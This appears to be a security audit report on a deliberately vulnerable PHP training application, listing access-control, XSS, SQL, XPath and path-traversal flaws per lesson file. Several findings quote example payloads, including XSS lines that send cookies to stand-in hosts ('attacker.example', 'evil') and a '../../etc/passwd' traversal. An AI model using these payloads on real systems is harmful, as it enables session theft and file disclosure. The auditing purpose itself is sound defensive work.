
## challenges/single/AccessControlMatrix/index.php



### MEDIUM Reflected Cross-Site Scripting
- **File**: `challenges/single/AccessControlMatrix/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```
            $string = "<h4>User $_POST[user] [".
                $userRoleTitle."] requested Resource $resource : ";
```
- **Explanation**: The values of `$_POST['user']` and `$_POST['resource']` are concatenated directly into HTML without encoding or validation. An attacker can submit a value containing HTML/JavaScript (for example `<script>...` or `<img src=x onerror=...>`) and have it reflected in the rendered page, allowing script execution in the victim's browser, session theft, or forced actions.

### HIGH Broken Access Control
- **File**: `challenges/single/AccessControlMatrix/index.php:139`
- **CWE**: CWE-269
- **Evidence**:
```
          \jf::$RBAC->Permissions->Assign($roleId2, $permId5);
```
- **Explanation**: `$roleId2` is the `user` role and `$permId5` is the `account_manager` permission. Assigning `account_manager` to the low-privileged `user` role violates least privilege. An attacker authenticated as a regular user can request the `account_manager` resource and have `\jf::Check` return true, gaining access to a privileged resource that should be restricted to administrators.

## challenges/single/BusinessLayerAccessControl/index.php



### HIGH Broken access control: unauthorized user deletion
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91`
- **CWE**: CWE-285
- **Evidence**:
```
              } elseif ($_POST['action'] == "Delete") {
                  $loggedUser = $this->getSessionData(self::SESSION_NAME);
  
                  if ($_POST['user'] == $loggedUser) {
                      //User trying to delete himself. Error!!
                      $this->addErrorMessage("Cannot delete itself");
                  } else {
  
                      $loggedInUserRole = $this->getRole($loggedUser);
                      if ($loggedInUserRole == "employee") {
                          $this->setCompleted(true);
                      }
  
                      $this->deleteUser($_POST['user']);
                  }
```
- **Explanation**: The Delete action is only shown to admins in the UI, but the server does not require an authenticated admin role before calling `deleteUser`. An attacker can send `POST action=Delete&user=<victim_id>` while logged in as any non-target user, causing arbitrary user records to be deleted. This results in integrity loss and denial of service for affected accounts.

### HIGH Broken access control: unauthorized disclosure of sensitive user data
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87`
- **CWE**: CWE-639
- **Evidence**:
```
              } elseif ($_POST['action'] == "View") {
                  $this->showScreen3();
                  return true;
```
- **Explanation**: The View action invokes `showScreen3()` without checking whether the requester is authenticated or authorized to view the requested user. `showScreen3()` uses `$_POST['user']` to fetch a record and renders sensitive fields such as salary and `cc_no`. An attacker can send `POST action=View&user=<id>` to read arbitrary users' personal and credit-card data, including as an employee who should only see their own record or without authentication.

### MEDIUM Plaintext password storage
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:263`
- **CWE**: CWE-256
- **Evidence**:
```
      private function validateLogin($user, $pass)
      {
          $userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
          return (count($userResult) > 0 ? 1: 0);
      }
```
- **Explanation**: Passwords are stored in the database in cleartext and authentication compares the submitted password directly against the stored value. If the database is compromised, an attacker obtains all user passwords and can reuse them elsewhere; there is no salted hash or password-hashing mechanism.

### MEDIUM Hardcoded credentials
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:320`
- **CWE**: CWE-798
- **Evidence**:
```
              ('admin', 'John', 'Wayne', 'john', '129 Third St',
              'New York, NY', '610-213-1134', '200000', '4437334565679921', '30000')"
```
- **Explanation**: The reset method seeds the application with known default accounts, including an admin account with the password `"john"`. Anyone who knows or discovers these hardcoded credentials can authenticate as admin and perform privileged actions such as deleting users or viewing sensitive data.

## challenges/single/FailOpenAuthentication/index.php



### HIGH Fail-open authentication bypass due to improper exception handling
- **File**: `challenges/single/FailOpenAuthentication/index.php:76`
- **CWE**: CWE-755
- **Evidence**:
```
            $this->saveSessionData(self::SESSION_NAME, $_POST['username']);
            
            try {
                if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
                    // Login successful using valid credentials
                    // Do nothing
                } else {
                    // Login not successful. Delete the session, show the message
                    $this->deleteSessionData(self::SESSION_NAME);
                    $this->addErrorMessage("Invalid username or password");
                }
            } catch (\Exception $e) {
                // Because of the exception session
                // is not deleted and Login in successful
                $this->setCompleted(true);
            }
```
- **Explanation**: The session is created before credential validation and is only deleted in the normal failure path. If any exception occurs inside the `try` block, the `catch` block leaves the session active and marks the lesson completed, causing the application to treat the user as authenticated. An attacker can exploit this by forcing an exception during authentication (for example, through malformed or missing parameters if the runtime converts warnings/notices to exceptions), bypassing the password check and gaining an authenticated session.

### MEDIUM Hardcoded credentials
- **File**: `challenges/single/FailOpenAuthentication/index.php:31`
- **CWE**: CWE-798
- **Evidence**:
```
    const USERNAME = "webgoat";
    const PASSWORD = "webgoat";
```
- **Explanation**: Valid authentication credentials are hardcoded in the source code. Anyone with access to the source repository or deployed source can use these credentials to authenticate as `webgoat`, leading to unauthorized access to the application or lesson functionality.

## challenges/single/ForcedBrowsing/index.php



### [HIGH] Missing access control to configuration page (forced browsing)
- **File**: `challenges/single/ForcedBrowsing/index.php:64`
- **CWE**: CWE-285
- **Evidence**:
```php
if (preg_match("#/conf$#", $_REQUEST['__r'])) {
    $this->setCompleted(true);
    $this->showConfig();
}
```
- **Explanation**: The configuration page is served whenever the request path ends with `/conf`, without any authentication or authorization check. An attacker can discover or guess the URL and access the hidden configuration page, which the code describes as allowing admin password reset, leading to account takeover or unauthorized configuration changes.

## challenges/single/ForgotPassword/index.php



### [HIGH] Hardcoded credentials
- **File**: `challenges/single/ForgotPassword/index.php:32`
- **CWE**: CWE-798
- **Evidence**:
```
const USERNAME = "admin";
const FAV_COLOR = "green";
const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: The source code contains the admin password and the password-reset answer in plaintext. Anyone who can access the source code, repository, backup, or deployed artifact can obtain the credential and bypass the password-reset flow, leading to account takeover.

### [HIGH] Brute-forceable password reset without rate limiting
- **File**: `challenges/single/ForgotPassword/index.php:73`
- **CWE**: CWE-307
- **Evidence**:
```
if ($_POST['username'] == self::USERNAME && $_POST['color'] == self::FAV_COLOR) {
    // If the submission is correct
    $this->setCompleted(true);

    //Remove the form
    $this->htmlContent = substr($this->htmlContent, 0, strpos($this->htmlContent, "<!--BeginForm-->"));

    //Show the password
    $message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
    $this->htmlContent .= $message;
}
```
- **Explanation**: The password is disclosed after a low-entropy security question is answered, and the endpoint does not implement lockout, rate limiting, CAPTCHA, or other brute-force protections. An attacker can repeatedly submit candidate usernames and colors to recover the password and take over the account.

## challenges/single/HTTPOnly/index.php



### LOW Session cookie lacks HttpOnly flag
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-614
- **Evidence**:
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The cookie is set with the HttpOnly attribute disabled, making it readable by client-side JavaScript. If an attacker can execute script in the user's browser, such as through XSS, they can retrieve this session-like cookie value and potentially use it for session theft or impersonation if the application relies on this cookie for session identification.

## challenges/single/HiddenFields/index.php



### HIGH Externally Controlled Price Calculation
- **File**: `challenges/single/HiddenFields/index.php:65`
- **CWE**: CWE-472
- **Evidence**:
```
$amountCharged = $_POST['quantity'] * $_POST['price'];
$this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

if ($_POST['price'] < 3000) {
    $this->setCompleted(true);
}
```
- **Explanation**: The application trusts client-submitted `quantity` and `price` values from hidden form fields without server-side validation or authoritative price lookup. An attacker can intercept and modify the POST request to set an arbitrary or negative price, causing the server to calculate and display an incorrect charge and mark the lesson as completed. In a real application, this would allow price manipulation, financial fraud, or business-logic bypass.

## challenges/single/LogSpoofing/index.php



### MEDIUM Reflected cross-site scripting via unencoded username output
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```
            $userName = urldecode($_POST['username']);

            if (strpos($userName, "\n") !== false) {   // If the submission is correct
                $this->setCompleted(true);
                $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
            }
            $this->htmlContent .= " $userName";
```
- **Explanation**: The `username` POST parameter is URL-decoded and appended to `$this->htmlContent` without HTML entity encoding. An attacker can submit a value such as `<img src=x onerror=alert(document.cookie)>` as `username`; the script reflects it into the HTML response, allowing execution of arbitrary JavaScript in the victim's browser. This can lead to session theft, CSRF, or account compromise.

## challenges/single/NumericSQLInjection/index.php



### [CRITICAL] SQL injection in weather lookup
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: `getWeatherInfo()` receives `$_POST['station']` from line 106 without validation or parameterization and concatenates it directly into a SQL statement. An attacker can submit a value such as `101 OR 1=1` or a UNION-based payload to read arbitrary rows, modify data, or compromise the database depending on the database user’s privileges.

### [MEDIUM] Reflected cross-site scripting in lesson output
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "<div class='alert alert-warning'>
    SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The raw `station` POST parameter is inserted into HTML without output encoding. An attacker can craft a link with a malicious `station` value, such as `</div><script>alert(1)</script>` or `<img src=x onerror=alert(1)>`, and cause arbitrary JavaScript execution in the victim’s browser, enabling session theft or malicious actions.

## challenges/single/PathBasedAccessControl/index.php



### [HIGH] Path traversal leading to arbitrary local file read
- **File**: `challenges/single/PathBasedAccessControl/index.php:87`
- **CWE**: CWE-22
- **Evidence**:
```php
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    // Add pre tags so that file is displayed in actual format
    $this->htmlContent .= "$fileName<pre>";
    $this->htmlContent .= file_get_contents($filePath);
    $this->htmlContent .= "</pre>";
```
- **Explanation**: The `file` POST parameter is concatenated directly to `$allowedDir` without validating that the resolved path remains inside the intended directory. An attacker can submit a value such as `file=../../etc/passwd` or `file=../../../config/...` to make `$filePath` point outside the allowed `files/` directory. If the target file exists, its contents are read and returned to the user, enabling disclosure of sensitive local files such as configuration files, credentials, source code, or other application data.

## challenges/single/SessionFixation/index.php



## challenges/single/WeakAuthenticationCookie/index.php



### HIGH Predictable authentication cookie
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:131`
- **CWE**: CWE-340
- **Evidence**:
```
private function encode($string)
{
    for ($i = 0; $i < strlen($string); $i++) {
        $string[$i] = chr(ord($string[$i]) + 1);
    }

    return strrev($string);
}
```
- **Explanation**: This deterministic, reversible transform is used to create the `AuthCookie` value from a known username and the hardcoded salt `12345`. Because no randomness or secret key is used, an attacker can compute a valid cookie for any known user, including `alice`, and send it to bypass authentication and impersonate the user.

### LOW Sensitive cookie without HttpOnly flag
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:72`
- **CWE**: CWE-1004
- **Evidence**:
```
setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME1.self::SALT));
```
- **Explanation**: The sensitive authentication cookie is set without the `HttpOnly` attribute, making it accessible to JavaScript. If an XSS or other client-side injection exists, an attacker can steal the cookie and hijack the authenticated session.

## challenges/single/XPATHInjection/index.php



### HIGH XPath Injection in Authentication Query
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-610
- **Evidence**:
```
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: User-supplied `username` and `pass` values are interpolated directly into an XPath expression without validation or escaping. An attacker can craft input to alter the XPath predicate, bypass the login check, and retrieve employee records such as `loginID`, `accountno`, and `salary`. This allows unauthenticated access to sensitive data and authentication bypass.

## challenges/single/XSS1/index.php



### [HIGH] Reflected Cross-Site Scripting (XSS) via unsanitized PIN input
- **File**: `challenges/single/XSS1/index.php:71`
- **CWE**: CWE-79
- **Evidence**:
```php
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
}
```
- **Explanation**: The `pin` POST parameter is inserted directly into the HTML response without output encoding or sanitization. An attacker can supply a malicious value such as `<script>document.location='https://attacker.example/steal?c='+document.cookie</script>` in the `pin` field. Because the value is reflected inside an HTML element, the injected script executes in the victim’s browser when the crafted form submission is processed. This can allow session hijacking via `JSESSIONID` theft or exfiltration of sensitive form data, such as credit card fields.

## challenges/single/XSS2/index.php



### HIGH Stored Cross-Site Scripting
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "<li>$message[message]</li>";
```
- **Explanation**: The message supplied by the user in `$_POST['message']` is stored in the database and later rendered into HTML without output encoding. An attacker can submit a payload such as `<script>document.location='http://evil/?c='+document.cookie</script>` or an event handler, and when any user views the message list the script executes in their browser, allowing session theft, credential phishing, or malicious actions on the site.

## challenges/single/XSS3/index.php



### [HIGH] Cross-Site Scripting (XSS)
- **File**: `challenges/single/XSS3/index.php:62`
- **CWE**: CWE-79
- **Evidence**:
```
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
- **Explanation**: The `message` POST parameter is passed to `addMessage()` without sanitization or output encoding. If the lesson message is rendered as raw HTML, an attacker can submit a payload such as `<img src=x onerror=alert(document.cookie)>` and have JavaScript executed in a victim’s browser. This can lead to session theft, credential capture, or other client-side compromise.
